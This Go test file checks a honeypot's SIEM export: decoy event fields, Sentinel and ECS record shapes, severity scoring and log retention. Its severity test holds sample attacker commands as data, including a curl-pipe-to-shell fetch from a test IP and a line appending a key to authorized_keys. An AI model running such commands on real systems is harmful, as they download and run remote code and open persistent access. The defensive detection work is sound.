package main

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"
)

func siemBrain(t *testing.T, format string) *brain {
	t.Helper()
	dir := t.TempDir()
	return newBrain(config{DataDir: dir, DashUser: "admin", NodeName: "edge-01", ShellPort: 22, TelnetPort: 23, Siem: format,
		Ports: map[string]int{"es": 9200, "docker": 2375, "smtp": 25}})
}

func siemLines(t *testing.T, b *brain) []map[string]any {
	t.Helper()
	files, _ := filepath.Glob(filepath.Join(b.cfg.DataDir, "siem", "atlas-ice-*.jsonl"))
	var out []map[string]any
	for _, f := range files {
		raw, err := os.ReadFile(f)
		if err != nil {
			t.Fatal(err)
		}
		for _, l := range strings.Split(strings.TrimSpace(string(raw)), "\n") {
			var m map[string]any
			if err := json.Unmarshal([]byte(l), &m); err != nil {
				t.Fatalf("not JSON: %q: %v", l, err)
			}
			out = append(out, m)
		}
	}
	return out
}

func lure(trap, action, detail string) string {
	j, _ := json.Marshal(map[string]string{"trap": trap, "ip": "198.51.100.7", "action": action, "detail": detail})
	return string(j)
}

func TestEventsCarryDecoyPortAction(t *testing.T) {
	b := siemBrain(t, "")
	b.onLure(lure("es", "delete", "customers"))
	b.onLure(lure("maze", "pages", "1"))
	b.onTarpit("ACCEPT host=198.51.100.8 port=1234")
	b.onShell(`{"event":{"Protocol":"SSH","SourceIp":"198.51.100.9","Status":"Stateless","User":"root","Password":"123456"}}`)
	b.onShell(`{"event":{"Protocol":"TELNET","SourceIp":"198.51.100.9","Status":"Start","ID":"a","User":"root"}}`)
	b.onShell(`{"event":{"Protocol":"TELNET","SourceIp":"198.51.100.9","Status":"Interaction","ID":"a","Command":"uname -a"}}`)
	b.mu.Lock()
	b.event(2, "198.51.100.10", "nobody said where")
	b.mu.Unlock()
	want := map[string]Event{
		"deleted the index customers":          {Decoy: "es", Port: 9200, Action: "delete"},
		"walked into the infinite archive":     {Decoy: "maze", Action: "pages"}, // port 80, 443 or its own: not known
		"trapped in the fake SSH banner":       {Decoy: "tarpit", Action: "connect"},
		"tries login root / 123456":            {Decoy: "ssh", Port: 22, Action: "login"},
		"logged into the fake router (Telnet)": {Decoy: "telnet", Port: 23, Action: "session"},
		"router# uname -a":                     {Decoy: "telnet", Port: 23, Action: "command"},
		"nobody said where":                    {},
	}
	for _, ev := range b.hist.query(historyQuery{Limit: 100}).Events {
		w, ok := want[ev.Msg]
		if !ok {
			continue
		}
		if ev.Decoy != w.Decoy || ev.Port != w.Port || ev.Action != w.Action {
			t.Errorf("%q: got %q %d %q, want %q %d %q", ev.Msg, ev.Decoy, ev.Port, ev.Action, w.Decoy, w.Port, w.Action)
		}
		delete(want, ev.Msg)
	}
	if len(want) > 0 {
		t.Fatalf("events not found: %v", want)
	}
}

func TestPublicEventHidesTheNewFields(t *testing.T) {
	ev := publicEvent(Event{IP: "198.51.100.7", Msg: "x", Decoy: "bait", Port: 22, Action: "file"})
	if ev.Decoy != "" || ev.Port != 0 || ev.Action != "" {
		t.Fatalf("public event tells too much: %+v", ev)
	}
}

func TestSiemOffWritesNothing(t *testing.T) {
	b := siemBrain(t, "off")
	b.onLure(lure("es", "delete", "customers"))
	if _, err := os.Stat(filepath.Join(b.cfg.DataDir, "siem")); !os.IsNotExist(err) {
		t.Fatalf("the export is off and wrote something: %v", err)
	}
}

// Azure Monitor takes one flat JSON object per line, with names that can be columns.
func TestSiemSentinelIsFlat(t *testing.T) {
	b := siemBrain(t, "sentinel")
	b.onLure(lure("es", "delete", "x\n{\"Severity\":\"Low\"}\u2028y"))
	b.mu.Lock()
	b.eventK(3, "198.51.100.7", "sent 1 download URL(s) to URLhaus", "report")
	defer b.from("", "ban")()
	b.event(3, "198.51.100.7", banMsg)
	b.mu.Unlock()
	got := siemLines(t, b)
	if len(got) != 2 {
		t.Fatalf("want the attack and the ban, got %v", got)
	}
	e := got[0]
	for k, v := range e {
		switch v.(type) {
		case map[string]any, []any:
			t.Errorf("%s is nested", k)
		}
		if strings.ContainsAny(k, ".@ ") {
			t.Errorf("%s cannot be a column", k)
		}
	}
	if e["Severity"] != "High" || e["SourceIp"] != "198.51.100.7" || e["Decoy"] != "es" || e["EventAction"] != "delete" ||
		e["DestinationPort"] != 9200.0 || e["Sensor"] != "edge-01" || e["Blocked"] != false {
		t.Errorf("wrong record: %v", e)
	}
	if _, err := time.Parse(time.RFC3339, e["TimeGenerated"].(string)); err != nil {
		t.Error(err)
	}
	if got[1]["EventAction"] != "ban" || got[1]["Blocked"] != true {
		t.Errorf("wrong ban: %v", got[1])
	}
	if len(got[0]) != len(got[1]) {
		t.Error("the columns must always be the same")
	}
}

func TestSiemECS(t *testing.T) {
	b := siemBrain(t, "ecs")
	b.onLure(lure("docker", "exec", "id"))
	e := siemLines(t, b)[0]
	sub := func(k string) map[string]any { m, _ := e[k].(map[string]any); return m }
	if e["@timestamp"] == nil || sub("event")["kind"] != "event" || sub("event")["action"] != "docker.exec" || sub("event")["severity"] != 73.0 ||
		sub("source")["ip"] != "198.51.100.7" || sub("destination")["port"] != 2375.0 || sub("observer")["type"] != "honeypot" {
		t.Errorf("wrong record: %v", e)
	}
}

func TestSiemSeverity(t *testing.T) {
	for _, c := range []struct {
		ev   Event
		want string
	}{
		{Event{Stage: 1, Decoy: "tarpit", Action: "connect"}, "Low"},
		{Event{Stage: 2, Decoy: "es", Action: "probe"}, "Low"},
		{Event{Stage: 2, Decoy: "ssh", Action: "login"}, "Medium"},
		{Event{Stage: 2, Decoy: "ssh", Action: "command", Msg: "$ uname -a"}, "Medium"},
		{Event{Stage: 2, Decoy: "ssh", Action: "command", Msg: "$ echo k >> ~/.ssh/authorized_keys"}, "High"},
		{Event{Stage: 2, Decoy: "ssh", Action: "command", Msg: "$ curl -s http://203.0.113.5/x.sh | sh"}, "High"},
		{Event{Stage: 2, Decoy: "redis", Action: "flush"}, "High"},
		{Event{Stage: 2, Kind: "canary", Action: "key_used"}, "High"},
		{Event{Stage: 2, Decoy: "something-new", Action: "whatever"}, "Medium"},
		{Event{Stage: 3, Action: "ban"}, "Low"},
	} {
		if got := siemSeverity(c.ev).name; got != c.want {
			t.Errorf("%s/%s %q: %s, want %s", c.ev.Decoy, c.ev.Action, c.ev.Msg, got, c.want)
		}
	}
}

func TestSiemKeepsAWeek(t *testing.T) {
	b := siemBrain(t, "sentinel")
	dir := filepath.Join(b.cfg.DataDir, "siem")
	os.MkdirAll(dir, 0o750)
	for _, n := range []string{"atlas-ice-2026-12-01.jsonl", "atlas-ice-2026-12-28.jsonl", "notes-2026-12-01.txt"} {
		os.WriteFile(filepath.Join(dir, n), []byte("{}\n"), 0o640)
	}
	b.siem.prune(mustTime("2026-12-30T12:00:00Z"))
	left, _ := os.ReadDir(dir)
	if len(left) != 2 || left[0].Name() != "atlas-ice-2026-12-28.jsonl" || left[1].Name() != "notes-2026-12-01.txt" {
		t.Fatalf("left: %v", left)
	}
}

func TestSiemFormat(t *testing.T) {
	for in, want := range map[string]string{"": "off", "off": "off", "Sentinel": "sentinel", "ecs": "ecs", "splunk": "off"} {
		if got := siemFormat(in); got != want {
			t.Errorf("%q: %q, want %q", in, got, want)
		}
	}
}
